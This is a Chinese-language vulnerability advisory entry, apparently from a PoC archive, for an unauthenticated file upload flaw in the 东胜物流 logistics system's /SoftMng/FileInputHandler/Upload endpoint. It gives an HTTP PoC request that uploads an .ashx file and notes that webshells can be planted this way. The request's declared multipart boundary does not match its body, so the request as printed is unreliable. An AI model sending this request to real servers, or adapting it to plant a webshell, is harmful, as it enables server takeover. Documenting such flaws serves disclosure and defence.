---
title: 东胜物流 /SoftMng/FileInputHandler/Upload 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传,HW-2025,AI
vendor: 东胜
product: 东胜物流
published: '2025-07-08'
poc: Public
language: http
source: https://gobysec.net/updates#Dongsheng
biupoc_url: https://poc.biu.life/ti/7oPFGD9EPxRjdCZypBqxFZTzHHEDBZAwyo6gJ6WrVbs8KTM4JiqoyZeqPxW5v-A4HDFreGK88aldQB31UyZil9wKBMvji3-E2wEmQkRlCWkgdSFsp9pmroY5Cw
references:
- https://www.ihonker.com/thread-33364-1-1.html
- https://mrxn.net/jswz/dongsheng-SoftMng-FileInputHandler-Upload-RCE.html
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.ihonker.com/forum.php?mod=viewthread&tid=33364
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# 东胜物流 /SoftMng/FileInputHandler/Upload 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7oPFGD9EPxRjdCZypBqxFZTzHHEDBZAwyo6gJ6WrVbs8KTM4JiqoyZeqPxW5v-A4HDFreGK88aldQB31UyZil9wKBMvji3-E2wEmQkRlCWkgdSFsp9pmroY5Cw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传,HW-2025,AI
- **影响产品**：东胜物流
- **收录日期**：2025-07-08
- **PoC 状态**：Public

## 描述

东胜物流系统是一款用于物流管理的系统。该系统的 /SoftMng/FileInputHandler/Upload 接口存在未授权的文件上传漏洞。攻击者可以通过该接口上传恶意文件（如webshell），从而获取服务器权限，导致系统安全受到严重威胁。

## PoC

```http
POST /SoftMng/FileInputHandler/Upload HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryTqkdY1lCvbvpmown

------WebKitFormBoundaryaKljzbg49Mq4ggLz
Content-Disposition: form-data; name="LoadFile"; filename="1.ashx"
Content-Type: application/octet-stream

12312
------WebKitFormBoundaryaKljzbg49Mq4ggLz--
```

独立文件：[`pocs/2025/2025_东胜物流-softmng-fileinputhandler-upload-文件上传漏洞.http`](../../pocs/2025/2025_东胜物流-softmng-fileinputhandler-upload-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Dongsheng
- https://www.ihonker.com/thread-33364-1-1.html
- https://mrxn.net/jswz/dongsheng-SoftMng-FileInputHandler-Upload-RCE.html
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.ihonker.com/forum.php?mod=viewthread&tid=33364
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
